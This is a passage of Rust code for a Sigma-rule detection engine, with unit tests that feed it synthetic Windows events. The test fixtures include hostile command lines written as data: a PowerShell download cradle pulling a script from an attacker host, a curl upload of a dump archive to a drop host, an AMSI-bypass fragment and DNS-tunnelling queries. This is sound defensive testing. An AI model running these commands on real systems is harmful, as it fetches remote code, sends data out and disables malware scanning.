            let custom_path = dir.join("custom_rules.yml");
            let mut serialized_docs = Vec::new();
            for val in guard.custom_docs.values() {
                if let Ok(s) = serde_yaml_ng::to_string(val) {
                    serialized_docs.push(s);
                }
            }
            if !serialized_docs.is_empty() {
                let _ = fs::write(custom_path, serialized_docs.join("---\n"));
            }
        }

        last_summary.ok_or_else(|| "Failed to add Sigma rule".to_string())
    }

    /// Enable or disable a loaded Sigma rule live by `rule_id`.
    pub fn toggle_rule(&self, rule_id: &str) -> Result<SigmaRuleSummary, String> {
        let mut guard = self
            .inner
            .lock()
            .map_err(|_| "Sigma engine lock poisoned".to_string())?;
        let rule = guard
            .rules
            .get_mut(rule_id)
            .ok_or_else(|| format!("Sigma rule not found: {rule_id}"))?;
        let next = !rule.enabled();
        rule.set_enabled(next);
        Ok(rule.to_summary())
    }

    /// Return full Sigma engine status, rules list, and recent hits.
    pub fn status(&self) -> SigmaStatus {
        let Ok(guard) = self.inner.lock() else {
            return SigmaStatus::default();
        };
        let rules: Vec<SigmaRuleSummary> = guard
            .rule_order
            .iter()
            .filter_map(|id| guard.rules.get(id).map(|r| r.to_summary()))
            .collect();
        SigmaStatus {
            rules_loaded: rules.len(),
            total_evaluations: guard.total_evaluations,
            total_hits: guard.total_hits,
            rules,
            recent_hits: guard.recent_hits.iter().cloned().collect(),
        }
    }
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn loads_all_20_bundled_sigma_rules_and_v2_correlations() {
        let engine = LiveSigmaEngine::new(None);
        let st = engine.status();
        assert_eq!(st.rules_loaded, 24, "expected 20 core + 4 v2 correlation Sigma rules");
        assert_eq!(st.rules[0].id, "tracebox-sigma-001");
        assert_eq!(st.rules[19].id, "tracebox-sigma-020");
        assert_eq!(st.rules[20].id, "tracebox-sigma-v2-001");
        assert_eq!(st.rules[20].rule_type, "correlation");
    }

    #[test]
    fn matches_authentic_events_across_categories_and_respects_not_filter() {
        let engine = LiveSigmaEngine::new(None);

        // 1. Browser spawning PowerShell (tracebox-sigma-001) + Encoded PowerShell (tracebox-sigma-003)
        let proc_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_browser_ps",
                "event_id": 1,
                "parent_image": "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe -enc SQBFAFgA",
                "pid": 4100
            })],
            "sysmon",
        );
        let ids: Vec<&str> = proc_hits.iter().map(|h| h.rule_id.as_str()).collect();
        assert!(ids.contains(&"tracebox-sigma-001"), "expected tracebox-sigma-001, got {ids:?}");
        assert!(ids.contains(&"tracebox-sigma-003"), "expected tracebox-sigma-003, got {ids:?}");

        // 2. Download cradle with `not filter_tracebox` (tracebox-sigma-004)
        let filtered_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_tracebox_safe",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe Invoke-WebRequest https://example.com; Get-DnsClientCache"
            })],
            "sysmon",
        );
        assert!(
            !filtered_hits.iter().any(|h| h.rule_id == "tracebox-sigma-004"),
            "filter_tracebox must suppress tracebox-sigma-004"
        );

        let malicious_cradle = engine.evaluate_events(
            &[json!({
                "id": "ev_bad_cradle",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe IEX (New-Object Net.WebClient).DownloadString('https://attacker.tld/a.ps1')"
            })],
            "sysmon",
        );
        assert!(
            malicious_cradle.iter().any(|h| h.rule_id == "tracebox-sigma-004"),
            "expected tracebox-sigma-004 on download cradle"
        );

        // 3. Security SACL 4663 Canary access (tracebox-sigma-012)
        let sacl_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_sacl_4663",
                "event_id": 4663,
                "object_name": "C:\\Users\\Analyst\\Documents\\Tracebox-Canary\\client_secrets.csv",
                "process_name": "C:\\Windows\\System32\\powershell.exe",
                "pid": 5200
            })],
            "security",
        );
        assert!(
            sacl_hits.iter().any(|h| h.rule_id == "tracebox-sigma-012"),
            "expected tracebox-sigma-012 on 4663 canary access"
        );

        // 4. High-entropy DNS regex + entropy (tracebox-sigma-016) & cloud exfil domain (tracebox-sigma-017)
        let dns_hits = engine.evaluate_events(
            &[
                json!({
                    "id": "ev_dns_tunnel",
                    "event_id": 22,
                    "query_name": "4f8a9c1e7b2d6f0a8e3c5b1d.exfil-c2.net",
                    "image": "C:\\Windows\\System32\\powershell.exe"
                }),
                json!({
                    "id": "ev_dns_mega",
                    "event_id": 22,
                    "query_name": "upload.mega.nz",
                    "image": "C:\\Tools\\rclone.exe"
                }),
            ],
            "sysmon",
        );
        let dns_ids: Vec<&str> = dns_hits.iter().map(|h| h.rule_id.as_str()).collect();
        assert!(dns_ids.contains(&"tracebox-sigma-016"), "expected tracebox-sigma-016, got {dns_ids:?}");
        assert!(dns_ids.contains(&"tracebox-sigma-017"), "expected tracebox-sigma-017, got {dns_ids:?}");

        // 5. PowerShell ScriptBlock AMSI bypass (tracebox-sigma-005)
        let ps_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_ps_amsi",
                "event_id": 4104,
                "ScriptBlockText": "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
            })],
            "powershell",
        );
        assert!(
            ps_hits.iter().any(|h| h.rule_id == "tracebox-sigma-005"),
            "expected tracebox-sigma-005 on PowerShell AMSI ScriptBlock"
        );

        // 6. Deduplication: re-evaluating the exact same event must produce 0 new hits
        let dup_hits = engine.evaluate_events(
            &[json!({
                "id": "ev_sacl_4663",
                "event_id": 4663,
                "object_name": "C:\\Users\\Analyst\\Documents\\Tracebox-Canary\\client_secrets.csv"
            })],
            "security",
        );
        assert!(dup_hits.is_empty(), "duplicate (rule_id, event_id) must be deduplicated");
    }

    #[test]
    fn supports_live_add_rule_yaml_and_toggle_rule() {
        let tmp_dir = std::env::temp_dir().join(format!(
            "tracebox_sigma_test_{}",
            uuid::Uuid::new_v4()
        ));
        let engine = LiveSigmaEngine::new(Some(&tmp_dir));
        assert_eq!(engine.status().rules_loaded, 24);

        let custom_yaml = r#"
title: Custom Curl Exfil Probe
id: custom-curl-exfil-test
level: critical
tags:
  - attack.exfiltration
  - attack.t1041
logsource:
  category: process_creation
  product: windows
detection:
  selection_exe:
    Image|endswith: '\curl.exe'
  selection_args:
    CommandLine|contains|all:
      - '-T'
      - 'http'
  filter_localhost:
    CommandLine|contains: '127.0.0.1'
  condition: all of selection_* and not filter*
"#;

        let added = engine
            .add_rule_yaml(custom_yaml)
            .expect("custom Sigma YAML should compile");
        assert_eq!(added.id, "custom-curl-exfil-test");
        assert_eq!(added.mitre, vec!["T1041".to_string()]);
        assert_eq!(engine.status().rules_loaded, 25);

        let hits = engine.evaluate_events(
            &[json!({
                "id": "custom_ev_1",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\curl.exe",
                "command_line": "curl.exe -T C:\\Temp\\dump.zip https://drop.example/upload"
            })],
            "sysmon",
        );
        assert!(hits.iter().any(|h| h.rule_id == "custom-curl-exfil-test"));

        // Disable rule via toggle_rule and confirm it stops firing
        let toggled_off = engine
            .toggle_rule("custom-curl-exfil-test")
            .expect("toggle off");
        assert!(!toggled_off.enabled);

        let hits_while_off = engine.evaluate_events(
            &[json!({
                "id": "custom_ev_2",
                "event_id": 1,
                "image": "C:\\Windows\\System32\\curl.exe",
                "command_line": "curl.exe -T C:\\Temp\\dump2.zip https://drop.example/upload"
            })],
            "sysmon",
        );
        assert!(
            !hits_while_off
                .iter()
                .any(|h| h.rule_id == "custom-curl-exfil-test"),
            "disabled rule must not fire"
        );

        let toggled_on = engine
            .toggle_rule("custom-curl-exfil-test")
            .expect("toggle on");
        assert!(toggled_on.enabled);

        let _ = fs::remove_dir_all(&tmp_dir);
    }

    #[test]
    fn sigma_v2_correlations_fire_for_event_count_and_temporal_ordered() {
        let engine = LiveSigmaEngine::new(None);
        let t0 = chrono::Utc::now();

        // 1. event_count >= 3 within 60s for tracebox-sigma-018
        let mut fired_count_corr = false;
        for i in 0..3 {
            let ts = (t0 + chrono::Duration::seconds(i * 5)).to_rfc3339();
            let hits = engine.evaluate_events(
                &[json!({
                    "id": format!("disc_{i}"),
                    "timestamp": ts,
                    "event_id": 1,
                    "image": "C:\\Windows\\System32\\whoami.exe",
                    "command_line": "whoami.exe /all"
                })],
                "sysmon",
            );
            if hits.iter().any(|h| h.rule_id == "tracebox-sigma-v2-001") {
                fired_count_corr = true;
            }
        }
        assert!(fired_count_corr, "tracebox-sigma-v2-001 event_count correlation should fire");

        // 2. temporal_ordered: tracebox-sigma-018 then tracebox-sigma-014
        let _ = engine.evaluate_events(
            &[json!({
                "id": "ord_1",
                "timestamp": (t0 + chrono::Duration::seconds(1)).to_rfc3339(),
                "event_id": 1,
                "image": "C:\\Windows\\System32\\cmd.exe",
                "process_name": "whoami.exe",
                "command_line": "whoami.exe /groups"
            })],
            "sysmon",
        );
        let hits2 = engine.evaluate_events(
            &[json!({
                "id": "ord_2",
                "timestamp": (t0 + chrono::Duration::seconds(10)).to_rfc3339(),
                "event_id": 11,
                "process_name": "whoami.exe",
                "target_filename": "C:\\Users\\Public\\staging.zip"
            })],
            "sysmon",
        );
        assert!(
            hits2.iter().any(|h| h.rule_id == "tracebox-sigma-v2-002"),
            "tracebox-sigma-v2-002 temporal_ordered should fire"
        );

        // 3. Reject invalid correlation rules
        assert!(engine.add_rule_yaml("title: Bad\ncorrelation:\n  type: invalid\n  rules:\n    - tracebox-sigma-001\n  timespan: 60s\n").is_err());
        assert!(engine.add_rule_yaml("title: NoTs\ncorrelation:\n  type: event_count\n  rules:\n    - tracebox-sigma-001\n  condition:\n    gte: 2\n").is_err());
        assert!(engine.add_rule_yaml("title: ZeroTs\ncorrelation:\n  type: event_count\n  rules:\n    - tracebox-sigma-001\n  timespan: 0s\n  condition:\n    gte: 2\n").is_err());
        assert!(engine.add_rule_yaml("title: UnknownRef\ncorrelation:\n  type: event_count\n  rules:\n    - does-not-exist\n  timespan: 60s\n  condition:\n    gte: 2\n").is_err());
        assert!(engine.add_rule_yaml("title: BadGroup\ncorrelation:\n  type: event_count\n  rules:\n    - tracebox-sigma-001\n  group-by: 123\n  timespan: 60s\n  condition:\n    gte: 2\n").is_err());
        assert!(engine.add_rule_yaml("title: ZeroThresh\ncorrelation:\n  type: event_count\n  rules:\n    - tracebox-sigma-001\n  timespan: 60s\n  condition:\n    gte: 0\n").is_err());
    }

    #[test]
    fn t5_temporal_ordered_out_of_order_timestamps_fires() {
        let engine = LiveSigmaEngine::new(None);
        let t0 = chrono::DateTime::parse_from_rfc3339("2026-11-30T10:00:00Z")
            .unwrap()
            .with_timezone(&chrono::Utc);

        // Step 2 (archive staging at +60s) arrives BEFORE Step 1 (whoami recon at +10s)
        let hits_first = engine.evaluate_events(
            &[json!({
                "id": "ooo_staging",
                "timestamp": (t0 + chrono::Duration::seconds(60)).to_rfc3339(),
                "event_id": 11,
                "process_name": "whoami.exe",
                "target_filename": "C:\\Users\\Public\\ooo_staging.zip"
            })],
            "sysmon",
        );
        assert!(
            !hits_first.iter().any(|h| h.rule_id == "tracebox-sigma-v2-002"),
            "cannot fire temporal_ordered before recon step arrives"
        );

        let hits_second = engine.evaluate_events(
            &[json!({
                "id": "ooo_recon",
                "timestamp": (t0 + chrono::Duration::seconds(10)).to_rfc3339(),
                "event_id": 1,
                "image": "C:\\Windows\\System32\\whoami.exe",
                "process_name": "whoami.exe",
                "command_line": "whoami.exe /all"
            })],
            "sysmon",
        );
        assert!(
            hits_second.iter().any(|h| h.rule_id == "tracebox-sigma-v2-002"),
            "out-of-order earlier recon event must sort by ts_epoch and trigger tracebox-sigma-v2-002"
        );
    }

    #[test]
    fn t5_rejects_empty_all_and_unsupported_modifiers_and_chained_corr() {
        let engine = LiveSigmaEngine::new(None);

        let empty_all = "title: EmptyAll\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  sel:\n    Image|contains|all: []\n  condition: sel\n";
        assert!(engine.add_rule_yaml(empty_all).is_err(), "empty |all: [] must be rejected");

        for bad_mod in ["base64", "base64offset", "windash"] {
            let yml = format!(
                "title: BadMod_{bad_mod}\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  sel:\n    CommandLine|{bad_mod}: foo\n  condition: sel\n"
            );
            assert!(
                engine.add_rule_yaml(&yml).is_err(),
                "unsupported modifier |{bad_mod} must be rejected instead of no-op"
            );
        }

        let chained_corr = "title: ChainedCorr\ncorrelation:\n  type: event_count\n  rules:\n    - tracebox-sigma-v2-001\n  timespan: 60s\n  condition:\n    gte: 2\n";
        assert!(
            engine.add_rule_yaml(chained_corr).is_err(),
            "chained correlation-on-correlation rule must be rejected"
        );
    }

    #[test]
    fn t5_huge_timespan_does_not_wrap_negative_or_drop_events() {
        let engine = LiveSigmaEngine::new(None);
        let huge_corr = "id: t5-huge-ts-corr\ntitle: HugeTimespanCorr\nlevel: medium\ncorrelation:\n  type: event_count\n  rules:\n    - tracebox-sigma-018\n  group-by:\n    - process_name\n  timespan: 10000000000000000000s\n  condition:\n    gte: 2\n";
        engine
            .add_rule_yaml(huge_corr)
            .expect("huge timespan rule should clamp cleanly to i64::MAX");

        let t0 = chrono::DateTime::parse_from_rfc3339("2026-11-30T10:00:00Z")
            .unwrap()
            .with_timezone(&chrono::Utc);
        let mut fired = false;
        for i in 0..2 {
            let hits = engine.evaluate_events(
                &[json!({
                    "id": format!("huge_ev_{i}"),
                    "timestamp": (t0 + chrono::Duration::seconds(i * 10)).to_rfc3339(),
                    "event_id": 1,
                    "image": "C:\\Windows\\System32\\whoami.exe",
                    "process_name": "whoami.exe",
                    "command_line": "whoami.exe /all"
                })],
                "sysmon",
            );
            if hits.iter().any(|h| h.rule_id == "t5-huge-ts-corr") {
                fired = true;
            }
        }
        assert!(
            fired,
            "huge timespan correlation must not wrap negative or evict window events"
        );

        // Also directly verify push_corr_event handles u64::MAX without wrapping negative
        let mut inner = engine.inner.lock().unwrap();
        let w1 = inner.push_corr_event("direct_huge", "g", 1_764_000_000, "r1", "e1", u64::MAX);
        assert_eq!(w1.len(), 1);
        let w2 = inner.push_corr_event("direct_huge", "g", 1_764_000_010, "r1", "e2", u64::MAX);
        assert_eq!(w2.len(), 2, "u64::MAX timespan must not evict events");
    }
}
